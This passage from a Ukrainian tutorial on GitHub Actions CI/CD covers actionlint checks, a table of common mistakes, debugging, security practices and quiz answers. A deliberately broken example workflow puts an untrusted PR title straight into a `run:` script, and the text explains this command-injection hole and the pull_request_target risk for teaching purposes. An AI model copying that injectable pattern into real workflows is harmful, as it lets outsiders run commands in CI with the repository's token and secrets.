    `package` замість `packages`, `pyhton` замість `python`, заголовок PR прямо в `run:`, `needs: tests` замість `test`. Тепер перевіримо інструментом.

[`actionlint`](https://github.com/rhysd/actionlint) перевіряє файл локально: синтаксис, назви jobs у `needs`, контексти виразів, права, а з shellcheck — і скрипти в `run:`.

```text
$ actionlint workflows/ci.yml
$ echo $?
0

$ actionlint workflows/broken.yml
workflows/broken.yml:7:3: unknown permission scope "package". all available permission scopes are "actions", …, "packages", … [permissions]
workflows/broken.yml:17:31: property "pyhton" is not defined in object type {python: number} [expression]
workflows/broken.yml:18:30: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. … [expression]
workflows/broken.yml:19:3: job "deploy" needs job "tests" which does not exist in this workflow [job-needs]
```

GitHub відхилить лише дві з чотирьох: невідомий дозвіл і `needs` на неіснуючий job (workflow не запуститься). Дві інші пройдуть мовчки. `matrix.pyhton` стане порожнім рядком, і обидва jobs виконаються на версії Python за замовчуванням. Заголовок PR потрапить у скрипт як код.

Встановити: `pip install actionlint-py` (готовий бінарний файл) або завантажити з релізів. YAML-синтаксис без правил Actions перевіряє і `python -c "import yaml; yaml.safe_load(open('ci.yml'))"`, але змістових помилок він не бачить.

!!! tip "Інтерактивна схема"
    [CI/CD: від PR до образу в ghcr.io](../interactive/ci_cd_flow.html){ target=_blank }

## У News Hub { #news-hub }

| Механізм | У workflows репозиторію | Де розібрано |
|---|---|---|
| події, `paths`, `concurrency` | `news_hub.yml`, `steps.yml`: PR без `branches`, `paths` з самим workflow | [крок 12: тригери](../tutorials/12_ci_cd/triggers.md) |
| `needs`, `if` | `docker` після `tests`; `publish` після всіх і лише на push у `main` | [крок 12: порядок](../tutorials/12_ci_cd/order_and_parallel.md) |
| матриця | `python: ["3.11", "3.13"]`, `fail-fast: false`; у `steps.yml` — 13 папок | [крок 12: що перевіряти](../tutorials/12_ci_cd/what_to_check.md#matrix) |
| `services` | PostgreSQL 16 і Redis 7 з healthcheck | [крок 12](../tutorials/12_ci_cd/what_to_check.md#postgres) |
| кеш | `setup-python` з `cache: pip`; у `docs.yml` — `actions/cache` з тижневим ключем | — |
| права | `contents: read`; `packages: write` лише в `publish`; `docs.yml` — `contents: write` для `gh-pages` | [крок 12: права](../tutorials/12_ci_cd/permissions_and_publish.md#permissions) |
| секрети | справжніх немає; пароль smoke генерується й маскується (`::add-mask::`); gitleaks сканує всю історію | [крок 12: секрети](../tutorials/12_ci_cd/permissions_and_publish.md#secrets) |
| образ | `metadata-action` (`type=sha`, `latest`) + `build-push-action` у `ghcr.io`; `publish` чекає й на `supply-chain` | [крок 12: публікація](../tutorials/12_ci_cd/permissions_and_publish.md#publish) |
| ланцюг постачання | job `supply-chain`: lock синхронізований з `requirements.txt`, `pip-audit` по lock, gitleaks з `fetch-depth: 0`; `paths` містять і `.gitleaks.toml` | [вище](#supply-chain) |

Чого в News Hub немає: артефактів (лише вправа), кешу шарів Docker (`cache-from`), environments і автоматичного деплою. Деплой ручний, як на кроці 11.

## Типові помилки { #mistakes }

| Помилка | Наслідок | Як правильно |
|---|---|---|
| тести лише на своїй версії Python | залежність без підтримки старішої версії не помічено | матриця з найнижчою й найвищою підтримуваними версіями |
| `${{ github.event.* }}` прямо в `run:` | ін'єкція команд через заголовок PR чи назву гілки | через `env:` і `"$VAR"` |
| `pull_request_target` + `checkout` коду з PR | чужий код із секретами й правами запису | `pull_request` для перевірок |
| `permissions` не задано | права токена за налаштуванням репозиторію, у старих — запис | `contents: read` на весь workflow |
| `python-version: 3.10` без лапок | ставиться Python 3.1 або помилка | `"3.10"` |
| job залежить від пропущеного job | пропущений і він, деплой не стався | залежність від того, що справді виконалось |
| `path` артефакту відносно `working-directory` | `No files were found` | шлях від кореня репозиторію |
| однакове ім'я артефакту в матриці | конфлікт при завантаженні | ім'я з `matrix.*` |
| деплой за тегом `latest` | на сервер потрапляє не той образ, що перевіряли | digest з `outputs` |
| gitleaks після `actions/checkout` за замовчуванням | перевірено лише останній коміт, секрет з історії не знайдено | `fetch-depth: 0` |
| перевірка lock генерацією в новий файл | падає з кожним новим релізом на PyPI | генерувати в той самий `-o requirements.lock` і `git diff --exit-code` |
| `cancel-in-progress: true` для деплою | деплой обірвано посередині | `false` для деплою, `true` для перевірок PR |
| тест «зелений» через <code>&#124;&#124; true</code> | CI нічого не перевіряє | [крок 12: зелений CI, що нічого не перевіряє](../tutorials/12_ci_cd/what_to_check.md#or-true) |

## Налагодження { #debugging }

| Симптом | Що робити |
|---|---|
| workflow не запустився | `on`, `branches`, `paths`; вкладка Actions показує помилку розбору файла |
| job «Skipped» | його `if` або пропущений `needs`; дивись граф прогону |
| помилка виразу чи порожнє значення | `actionlint`; крок `run: echo '${{ toJSON(matrix) }}'` (лише для несекретних контекстів) |
| тест падає лише в CI | інша версія Python чи залежностей, немає сервісу; відтвори в чистому контейнері, як `ci_by_hand.py`: `docker run --rm -v "$PWD":/w -w /w python:3.11-slim …` |
| `No matching distribution found` лише на одній версії Python | у пакета `requires_python` вища за цю версію: перевір на PyPI або підніми найнижчу версію матриці |
| кеш не відновлюється | ключ змінився: дивись `Cache restored from key` / `Cache not found` у журналі кроку |
| деталі виконання | Re-run jobs → «Enable debug logging» (`ACTIONS_STEP_DEBUG`) |
| `Resource not accessible by integration` | токену бракує дозволу в `permissions` |

## Безпека { #security }

- **Найменші права**: `contents: read` за замовчуванням, запис — окремому job і лише там, де код уже перевірено (push у `main`, тег).
- **Секрети — у Secrets чи environment**, ніколи у файлі. Для PR з форку секретів немає, і це правильно.
- **Дані події — через `env:`.** Заголовок PR, назва гілки, текст коментаря задаються ззовні.
- **Сторонні дії — за SHA.** Перевіряй, хто автор дії і що вона робить з токеном.
- **Залежності — з lock і хешами**, перевірені на відомі вразливості до публікації; історія git — на секрети ([ланцюг постачання](#supply-chain)).
- **Деплой — через environment з правилами**: рецензенти, дозволені гілки, власні секрети.
- **Доступ CI до сервера — окремий ключ** з мінімальними правами (лише `docker compose pull && up`), а не особистий ключ адміністратора.

## Питання { #questions }

1. Яку помилку знайшов `ci_by_hand.py` на Python 3.10 і чому вона не видна на ноутбуці з новішим Python?
2. Чого бракує «CI руками», навіть якщо скрипт працює?
3. Чим `pull_request` відрізняється від `pull_request_target` з погляду безпеки?
4. Як передати digest образу з job `image` у job деплою?
5. Чому `deploy-production` залежить від `image`, а не від `deploy-staging`?
6. Скільки jobs дасть матриця прикладу і чому `include` з `python: "3.14"` додав новий?
7. Чим кеш відрізняється від артефакту?
8. Чому `run: echo "${{ github.event.pull_request.title }}"` небезпечний і як правильно?
9. Що дає `environment: production` понад звичайний job?
10. Чому для деплою `cancel-in-progress: false`?
11. Які дві помилки з `broken.yml` GitHub не покаже?

??? success "Відповіді"

    1. `pip` не зміг встановити `httpx2>=2.16`: пакет вимагає Python ≥ 3.11. На новішому Python він встановлюється, тож помилку видно лише на найнижчій версії.
    2. Його треба не забути запустити; результат не видно в PR; він повільний і послідовний; немає сервісів, збірки, публікації й безпечного зберігання секретів; ноутбук — не до кінця чиста машина.
    3. `pull_request` виконує код PR з обмеженим токеном і без секретів (для форків); `pull_request_target` виконується з повними правами й секретами цільової гілки — запускати в ньому код з PR небезпечно.
    4. `outputs` job (`digest: ${{ steps.build.outputs.digest }}`) і `needs.image.outputs.digest` у залежному job.
    5. На тег staging пропущено, а пропущений `needs` пропускає й залежний job: production не задеплоївся б ніколи.
    6. Три: 2 × 1 з добутку і ще одна, бо `python: "3.14"` змінив би наявне значення, тож `include` додає нову комбінацію.
    7. Кеш прискорює наступні прогони і може бути витіснений; артефакт — результат цього прогону з гарантованим строком зберігання.
    8. Вираз підставляється в текст скрипту до запуску shell: заголовок стає кодом. Правильно — `env: TITLE: ${{ … }}` і `"$TITLE"`.
    9. Правила захисту (рецензенти, гілки), власні секрети, історію деплоїв і `url`.
    10. Деплой, обірваний посередині, лишає сервер у невідомому стані; наступний має чекати.
    11. `matrix.pyhton` (порожній рядок — Python за замовчуванням) і заголовок PR у `run:` (ін'єкція).

## Що далі { #next }

[Мікросервіси чи моноліт: різниця і коли ділити](microservices.md) — CI зібрав образ одного застосунку; коли таких застосунків має стати кілька і що за це доведеться заплатити.

## Довідка { #reference }

- **CI** — перевірки кожної зміни на чистій машині; **CD** — артефакт (образ) з перевіреного коміту і його доставка за digest.
- **Workflow** = події `on:` + граф jobs (`needs`, `if`); кожен job — чиста машина; дані між jobs — `outputs` чи артефакти.
- **Матриця**: добуток + `include`/`exclude`; найнижча й найвища версії; `fail-fast: false`; версії рядками.
- **`services`**: контейнер поруч з job, адреса `localhost:порт`, healthcheck в `options`.
- **Кеш** — ключ з хешу файлів; **артефакт** — результат прогону з `if: always()`.
- **Безпека**: `pull_request` для перевірок; дані події через `env:`; `permissions` найменші; сторонні дії за SHA.
- **Деплой**: environment з рецензентами, `concurrency` з `cancel-in-progress: false`.
- **Ланцюг постачання**: lock синхронізований, `pip-audit`, gitleaks з `fetch-depth: 0`.
- **До push**: `actionlint`.

**Джерела:** GitHub Docs — [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax) (розділи «jobs.<job_id>.needs», «jobs.<job_id>.outputs», «jobs.<job_id>.strategy.matrix», «jobs.<job_id>.services», «concurrency»), [Events that trigger workflows](https://docs.github.com/en/actions/reference/workflows-and-actions/events-that-trigger-workflows), [Dependency caching](https://docs.github.com/en/actions/reference/workflows-and-actions/dependency-caching), [Store and share data with workflow artifacts](https://docs.github.com/en/actions/tutorials/store-and-share-data), [Managing environments for deployment](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments), [Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use); Docker — [Cache management with GitHub Actions](https://docs.docker.com/build/ci/github-actions/cache/), [docker/metadata-action](https://github.com/docker/metadata-action); [actionlint](https://github.com/rhysd/actionlint).
